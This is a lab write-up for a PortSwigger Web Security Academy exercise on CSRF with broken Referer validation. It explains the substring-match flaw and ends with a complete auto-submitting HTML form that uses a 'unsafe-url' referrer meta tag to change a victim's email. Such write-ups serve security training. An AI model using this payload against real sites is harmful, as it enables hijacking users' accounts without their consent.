---
title: "CSRF with Broken Referer Validation | PortSwigger"
description: >-
  CSRF with Broken Referer Validation notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: repeat
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# CSRF with Broken Referer Validation

### CSRF with Broken Referer Validation

{% embed URL="https://portswigger.net/web-security/CSRF/bypassing-referer-based-defenses/lab-referer-validation-broken" %}

The site's email change feature tries to block cross-domain requests by checking the **Referer** header, but the detection logic is bypassable. The objective of the lab: to host on the server an HTML page that creates a CSRF to change the visitor's email address.

### Account to Be Used

* **User**: `wiener`
* **Password**: `peter`

If `Referer` comes from a different domain, the request is refused.

<figure><img src="../../.gitbook/assets/image (3066).png" alt=""><figcaption></figcaption></figure>

If the `Referer` header is missing, the check also fails (the request is refused).

<figure><img src="../../.gitbook/assets/image (3067).png" alt=""><figcaption></figcaption></figure>

* The validation is looking for a **match** containing a certain string in `Referer`. It therefore accepts a `Referer` which **contains** this string, even if there is additional text around.
* Example of accepted string detected:/
`https://JORD4N.PRO0aa7004f039e530680480331005c00f0.web-security-academy.net`

<figure><img src="../../.gitbook/assets/image (3068).png" alt=""><figcaption></figcaption></figure>

#### Bypass Observed

* Rather than sending the request from `/exploit`, the `Referer` can be made to contain the accepted string (e.g. by building a URL that includes this string).

<kbd>/0aa7004f039e530680480331005c00f0.web-security-academy.net</kbd>

<figure><img src="../../.gitbook/assets/image (3069).png" alt=""><figcaption></figcaption></figure>

* Browsers impose security restrictions that prevent arbitrarily sending certain forms of `Referer`. To force the full `Referer` from the exploit page, add the following meta-direction in `<head>`:

```html
<meta name="referrer" content="unsafe-url">
```

This directive tells the browser to send the URL of the full original page as `Referer` even when browsing cross-origin (unsafe behavior).

```html
<head>
   <meta name="referrer" content="unsafe-url">
</head>

<form class="login-form" name="change-email-form" action="https://0aa7004f039e530680480331005c00f0.web-security-academy.net/my-account/change-email" method="POST">
    <input type="hidden" name="email" value="hacked@jord4n.pro">
</form>

<script>
document.forms[0].submit();
</script>
```
